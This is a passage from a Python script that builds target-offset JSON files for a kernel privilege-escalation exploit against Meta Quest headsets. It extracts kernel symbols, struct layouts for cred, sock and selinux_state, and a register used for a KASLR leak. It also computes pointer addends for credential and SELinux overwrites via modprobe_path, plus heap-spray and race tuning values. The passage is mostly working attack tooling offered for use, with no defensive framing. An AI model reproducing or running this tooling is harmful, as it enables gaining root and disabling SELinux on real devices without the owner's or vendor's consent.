                                     btf_path is not None)

        required_syms = ["_text", "_ctype", "udp_prot", "init_net", "selinux_state",
                         "modprobe_path", "prepare_creds", "kmem_cache_alloc",
                         "process_preds"]
        missing = [s for s in required_syms if s not in syms]
        if missing:
            die("missing kernel symbols: " + ", ".join(missing))
        if text & 0xFFF:
            die(f"_text is not page aligned: {text:#x}")

        # sk_data_ready callback target: a CFI jump-table stub when the kernel has
        # Clang CFI, otherwise the direct udp_lib_unhash function.
        if "udp_lib_unhash.cfi_jt" in syms and "udp_lib_unhash" in syms:
            sk_target_name = "udp_lib_unhash.cfi_jt"
            has_cfi = True
        elif "udp_lib_unhash" in syms:
            sk_target_name = "udp_lib_unhash"
            has_cfi = False
        else:
            die("missing udp_lib_unhash / udp_lib_unhash.cfi_jt symbol")
        has_io_uring = ("__arm64_sys_io_uring_setup" in syms or
                        "io_uring_setup" in syms)
        has_af_unix_stream = "unix_stream_sendmsg" in syms

        sym_off = {name: syms[name] - text for name in required_syms if name != "_text"}
        sym_off["sk_data_ready_target"] = syms[sk_target_name] - text
        sym_off["udp_lib_unhash"] = syms["udp_lib_unhash"] - text
        opt_syms = {}
        if "kptr_restrict" in syms:
            opt_syms["kptr_restrict"] = syms["kptr_restrict"] - text

        # register that carries _ctype at the process_preds WARN site
        proc_addr = syms["process_preds"]
        nxt = next((x for x in text_addrs if x > proc_addr), proc_addr + 0x2000)
        kaslr_reg = find_ctype_register(llvm_objdump, elf_path, proc_addr,
                                        syms["_ctype"], min(nxt, proc_addr + 0x4000))
        if not kaslr_reg:
            die("could not determine which GPR holds _ctype in process_preds "
                "(needed for the WARN-register KASLR leak)")
        if not re.fullmatch(r"x(19|2[0-8])", kaslr_reg):
            print(f"[!] WARNING: _ctype register {kaslr_reg} in process_preds is not "
                  "callee-saved; the WARN register dump may not contain _ctype",
                  file=sys.stderr)

        callsite = find_prepare_creds_callsite(llvm_objdump, elf_path,
                                              syms["prepare_creds"], syms["kmem_cache_alloc"])
        if callsite is None:
            die("could not find the kmem_cache_alloc call inside prepare_creds")
        sym_off["prepare_creds_alloc_callsite"] = callsite - text

        # struct layouts (BTF, or the built-in family fallback when BTF is absent)
        cred_size, cred_fields = get_struct("cred")
        sc_size, sc_fields = get_struct("sock_common")
        sk_size, sk_fields = get_struct("sock")
        sbh_size, sbh_fields = get_struct("sk_buff_head")
        inet_size, inet_fields = get_struct("inet_sock")
        if not btf_path:
            cmsg_off = recover_inet_cmsg_flags(syms, elf_path, llvm_objdump)
            inet_fields = {"cmsg_flags": (cmsg_off, 2)}
            print(f"[+] inet_sock.cmsg_flags from ip_cmsg_recv_offset: "
                  f"{cmsg_off:#x}")
        if btf_path:
            udp_size, udp_fields = get_struct("udp_sock")
        else:
            # The UDP object's obj_size is the authoritative udp_sock size.
            # This also covers early 4.19 kernels (e.g. 4.19.81) whose
            # udp_sock is smaller than the later 4.19.325 layout.
            _proto_size, proto_fields = get_struct("proto")
            obj_size_off = need(proto_fields, "obj_size", "proto")
            udp_off = syms["udp_prot"] - text
            if (udp_off < 0 or udp_off + obj_size_off + 4 > len(kernel)):
                die("could not read udp_prot.obj_size from boot image")
            udp_size = struct.unpack_from("<I", kernel,
                                          udp_off + obj_size_off)[0]
            if udp_size < 0x100 or udp_size > 0x2000 or (udp_size & 0x3F):
                die(f"implausible udp_sock size {udp_size:#x} from "
                    "udp_prot.obj_size")
            udp_fields = {}
            print(f"[+] udp_sock size from udp_prot.obj_size: {udp_size:#x}")
        sst_size, sst_fields = get_struct("selinux_state")

        # sanity checks on the layout assumptions the exploit makes
        if sc_size > sk_size:
            die("sock_common larger than sock")
        if "sk_rmem_alloc" not in sk_fields and "rmem_alloc" not in sk_fields:
            die("struct sock: neither sk_rmem_alloc nor sk_backlog.rmem_alloc found")
        if "enforcing" not in sst_fields or "initialized" not in sst_fields:
            die("struct selinux_state: enforcing/initialized fields not found in BTF")
        enf_off = sst_fields["enforcing"][0]
        ini_off = sst_fields["initialized"][0]
        if ini_off <= enf_off or enf_off + 8 > 16 or ini_off + 8 > 16:
            print(f"[!] WARNING: selinux_state enforcing={enf_off} initialized={ini_off} "
                  "is incompatible with the two-write permissive/initialized strategy",
                  file=sys.stderr)

        cred_alloc = (cred_size + 63) & ~63   # cred_jar uses SLAB_HWCACHE_ALIGN (64B line)
        # Q2/Quest Pro (4.19) normally start with CapBnd=0xc0 and a locked
        # SECURE_NOROOT.  Factory-reset/relocked Quest 3/3S (5.10) shells can
        # also start with CapBnd=0xc0 without the securebits lock.  The exploit
        # checks CapBnd/securebits at runtime and skips Phase 3 when the shell
        # already has the capabilities needed by the root child, so emit the
        # extra cred offsets for both kernel families.
        cap_bset_raise = bool(release and
                              (release.startswith("4.19") or
                               release.startswith("5.10")))
        cred_cap_fields = {
            "cap_permitted": hex(need(cred_fields, "cap_permitted", "cred")),
            "cap_effective": hex(need(cred_fields, "cap_effective", "cred")),
        }
        if cap_bset_raise:
            cred_cap_fields["securebits"] = hex(
                need(cred_fields, "securebits", "cred"))
            cred_cap_fields["cap_inheritable"] = hex(
                need(cred_fields, "cap_inheritable", "cred"))
            cred_cap_fields["cap_bset"] = hex(
                need(cred_fields, "cap_bset", "cred"))

        offsets_structs = {
            "cred": {
                "size": hex(cred_size),
                "alloc_size": hex(cred_alloc),
                "fields": cred_cap_fields,
            },
            "sock_common": {
                "size": hex(sc_size),
                "fields": {
                    "skc_family": hex(need(sc_fields, "skc_family", "sock_common")),
                    "skc_portaddr_node": hex(need(sc_fields, "skc_portaddr_node", "sock_common")),
                    "skc_prot": hex(need(sc_fields, "skc_prot", "sock_common")),
                    "skc_net": hex(need(sc_fields, "skc_net", "sock_common")),
                    "skc_flags": hex(need(sc_fields, "skc_flags", "sock_common")),
                    "skc_node": hex(need(sc_fields, "skc_node", "sock_common")),
                    "skc_refcnt": hex(need(sc_fields, "skc_refcnt", "sock_common")),
                },
            },
            "sock": {
                "size": hex(sk_size),
                "fields": {
                    "sk_receive_queue": hex(need(sk_fields, "sk_receive_queue", "sock")),
                    "sk_rmem_alloc": hex(need(sk_fields, "sk_rmem_alloc", "sock")
                                         if "sk_rmem_alloc" in sk_fields
                                         else sk_fields["rmem_alloc"][0]),
                    "sk_forward_alloc": hex(need(sk_fields, "sk_forward_alloc", "sock")),
                    "sk_rcvbuf": hex(need(sk_fields, "sk_rcvbuf", "sock")),
                    "sk_filter": hex(need(sk_fields, "sk_filter", "sock")),
                    "sk_data_ready": hex(need(sk_fields, "sk_data_ready", "sock")),
                    "sk_reuseport_cb": hex(need(sk_fields, "sk_reuseport_cb", "sock")),
                },
            },
            "sk_buff_head": {
                "size": hex(sbh_size),
                "fields": {
                    "prev": hex(need(sbh_fields, "prev", "sk_buff_head")),
                    "lock": hex(need(sbh_fields, "lock", "sk_buff_head")),
                },
            },
            "inet_sock": {
                "size": hex(inet_size),
                "fields": {"cmsg_flags": hex(need(inet_fields, "cmsg_flags", "inet_sock"))},
            },
            "udp_sock": {"size": hex(udp_size)},
            "selinux_state": {
                "size": hex(sst_size),
                "fields": {
                    k: hex(v[0]) for k, v in sst_fields.items()
                    if k in ("disabled", "enforcing", "checkreqprot", "initialized",
                             "policycap", "android_netlink_route",
                             "android_netlink_getneigh", "status_page", "avc",
                             "policy", "ss")
                },
            },
        }

        # exploit tuning + pointer addends chosen so low bytes encode the needed flags
        tuning = dict(DEFAULT_EXPLOIT)
        if a.exploit_tuning:
            tuning.update(json.load(open(a.exploit_tuning)))
        v2_delta = int(tuning.get("v2_delta", 0x20))
        scratch_add = int(tuning.get("scratch_addend", 0xE0))

        def addends_fit(off):
            low = off & 0xFF
            ca = (0xCF - low) & 0xFF
            ia = (0x01 - low) & 0xFF
            return (ca + v2_delta + 8 <= 256 and ia + 8 <= 256 and
                    ((off + ca) & 0xFF) == 0xCF and
                    ((off + ca + v2_delta) & 0xFF) == 0xEF and
                    ((off + ia) & 0xFF) == 0x01)

        scratch_name = "modprobe_path"
        actual_modprobe_off = syms["modprobe_path"] - text
        if not addends_fit(sym_off["modprobe_path"]):
            alt = locate_uevent_helper(syms, text_addrs, elf_path,
                                       llvm_objdump, text)
            if alt is not None and addends_fit(alt - text):
                sym_off["modprobe_path"] = alt - text
                scratch_name = "uevent_helper"
                print(f"[!] modprobe_path addends exceed 256 bytes; using "
                      f"uevent_helper at {alt:#x} (offset "
                      f"{sym_off['modprobe_path']:#x}) as the write scratch")
            else:
                shifted = find_shifted_modprobe_base(actual_modprobe_off,
                                                     v2_delta, scratch_add)
                if shifted is None:
                    die(f"modprobe_path offset {actual_modprobe_off:#x} cannot "
                        "satisfy the pointer-addend layout and no compatible "
                        "256-byte writable scratch array was found")
                base_off, _ca, _ia, _sa = shifted
                sym_off["modprobe_path"] = base_off
                scratch_name = "modprobe_path_shifted"
                print(f"[!] modprobe_path addends exceed 256 bytes; shifting "
                      f"scratch base by {base_off - actual_modprobe_off:+#x} "
                      f"to offset {base_off:#x} (actual modprobe_path "
                      f"{actual_modprobe_off:#x})")

        modprobe_low = sym_off["modprobe_path"] & 0xFF
        cap_add = (0xCF - modprobe_low) & 0xFF
        init_add = (0x01 - modprobe_low) & 0xFF
        if cap_add + v2_delta + 8 >= 256:
            print(f"[!] WARNING: cap pointer +8 ({cap_add + v2_delta + 8:#x}) leaves modprobe_path[256]; "
                  "choose different addends/target array", file=sys.stderr)
        if init_add + 8 >= 256:
            print(f"[!] WARNING: init pointer +8 ({init_add + 8:#x}) leaves modprobe_path[256]",
                  file=sys.stderr)
        if scratch_add + 8 > 256:
            die("scratch_addend + 8 exceeds modprobe_path[]")

        exploit = {
            "max_attempts": int(tuning["max_attempts"]),
            "pool": int(tuning["pool"]),
            "scans": int(tuning["scans"]),
            "close_delay_us": int(tuning["close_delay_us"]),
            "spray": int(tuning["spray"]),
            "spin_base_ns": int(tuning["spin_base_ns"]),
            "spin_step_ns": int(tuning["spin_step_ns"]),
            "spin_period": int(tuning["spin_period"]),
            "timer_ns": int(tuning["timer_ns"]),
            "cap_value_addend": f"{cap_add:#x}",
            "init_ptr_addend": f"{init_add:#x}",
            "scratch_addend": f"{scratch_add:#x}",
            "v2_delta": f"{v2_delta:#x}",
        }

        if not a.name:
            a.name = "q3_" + (build if build else (release or "unknown"))
        name = re.sub(r"[^A-Za-z0-9_.-]", "_", a.name)

        desc = f"Meta Quest 3 target, build {build or 'unknown'}, kernel {release or 'unknown'}"
        if model:
            desc = f"{model}" + (f" ({codename})" if codename else "") + \
                   f", build {build or 'unknown'}, kernel {release or 'unknown'}"

        target = {
            "schema": 1,
            "name": name,
            "description": desc,
            "device": {
                "model": model,
                "codename": codename,
                "build_incremental": build,
                "security_patch": secpatch,
                "kernel_release": release or "",
                "kernel_banner": banner or "",
                "architecture": "aarch64" if kernel[0x38:0x3C] == b"ARMd" or is_elf else "unknown",
            },
            "provenance": {
                "input_sha256": sha256(img),
                "kernel_sha256": kernel_sha,
                "vmlinux_elf_sha256": sha256(elf),
                "btf_sha256": sha256(btf) if btf else None,
                "btf_source": btf_src,
                "input_format": kinfo["format"],
                "kernel_offset": hex(kinfo["kernel_offset"]),
                "kernel_size": hex(kinfo["kernel_size"]),
                "symbol_base": hex(text),
            },
            "kernel": {
                "text_static": hex(text),
                "kaslr_leak_register": kaslr_reg,
                "kaslr_alignment": "0x200000",
                "features": {
                    "cfi": has_cfi,
                    "io_uring": has_io_uring,
                    "af_unix_stream": has_af_unix_stream,
                    "cap_bset_raise": cap_bset_raise,
                },
                "symbols": {
                    "ctype": hex(sym_off["_ctype"]),
                    "sk_data_ready_target": hex(sym_off["sk_data_ready_target"]),
                    "udp_lib_unhash": hex(sym_off["udp_lib_unhash"]),
                    "udp_prot": hex(sym_off["udp_prot"]),
                    "init_net": hex(sym_off["init_net"]),
                    "selinux_state": hex(sym_off["selinux_state"]),
                    "modprobe_path": hex(sym_off["modprobe_path"]),
                    "prepare_creds": hex(sym_off["prepare_creds"]),
                    "kmem_cache_alloc": hex(sym_off["kmem_cache_alloc"]),
                    "prepare_creds_alloc_callsite": hex(sym_off["prepare_creds_alloc_callsite"]),
                    **{k: hex(v) for k, v in opt_syms.items()},
                },
            },
            "structs": offsets_structs,
            "heap": {
                "fake_page_size": hex(a.fake_page_size),
                "fake_slot_size": hex(udp_size),
                "attr_len": hex(a.attr_len),
            },
            "exploit": exploit,
        }
        if scratch_name != "modprobe_path":
            target["provenance"]["write_scratch"] = scratch_name
            target["provenance"]["write_scratch_offset"] = hex(
                sym_off["modprobe_path"])
            target["provenance"]["actual_modprobe_path"] = hex(
                actual_modprobe_off)

        os.makedirs(a.out, exist_ok=True)
        outp = os.path.join(a.out, name + ".json")
        with open(outp, "w") as f:
            json.dump(target, f, indent=2)
            f.write("\n")

        print(f"[+] kernel: {kinfo['format']} offset={kinfo['kernel_offset']:#x} "
              f"size={kinfo['kernel_size']} sha256={kernel_sha[:16]}...")
        print(f"[+] kernel release: {release}")
        print(f"[+] banner: {(banner or '')[:160]}...")
        if btf:
            print(f"[+] BTF: {btf_src} ({len(btf)} bytes)")
        else:
            print(f"[+] struct layouts: {btf_src} (kernel has no BTF)")
        print(f"[+] _text={text:#x}")
        print(f"[+] KASLR leak register: {kaslr_reg}; CFI: {has_cfi}; "
              f"io_uring: {has_io_uring}; af_unix_stream: {has_af_unix_stream}")
        print(f"[+] sk_data_ready target: {sk_target_name} ({syms[sk_target_name]:#x})")
        for label, key in (("ctype", "_ctype"),
                           ("sk_data_ready_target", "sk_data_ready_target"),
                           ("udp_lib_unhash", "udp_lib_unhash"),
                           ("udp_prot", "udp_prot"),
                           ("init_net", "init_net"),
                           ("selinux_state", "selinux_state"),
                           ("modprobe_path", "modprobe_path"),
                           ("prepare_creds", "prepare_creds"),
                           ("kmem_cache_alloc", "kmem_cache_alloc"),
                           ("prepare_creds_alloc_callsite",
                            "prepare_creds_alloc_callsite")):
            print(f"    {label:32s} {sym_off[key]:#x}")
        print(f"[+] structs: cred={cred_size} sock={sk_size} sock_common={sc_size} "
              f"udp_sock={udp_size} selinux_state={sst_size}")
        print(f"[+] pointer addends: cap={cap_add:#x} init={init_add:#x} scratch={scratch_add:#x}")
        if scratch_name != "modprobe_path":
            print(f"[+] write scratch: {scratch_name} "
                  f"(actual modprobe_path={actual_modprobe_off:#x})")
        print(f"[+] wrote {outp}")
        if not build:
            print("[!] device.build_incremental is empty: pass --build <incremental> so the "
                  "exploit can auto-select this target on-device (or run with --device).")
    finally:
        if not a.keep_temp:
            shutil.rmtree(wd, ignore_errors=True)
        else:
            print(f"[*] kept temp work dir: {wd}")


if __name__ == "__main__":
    main()
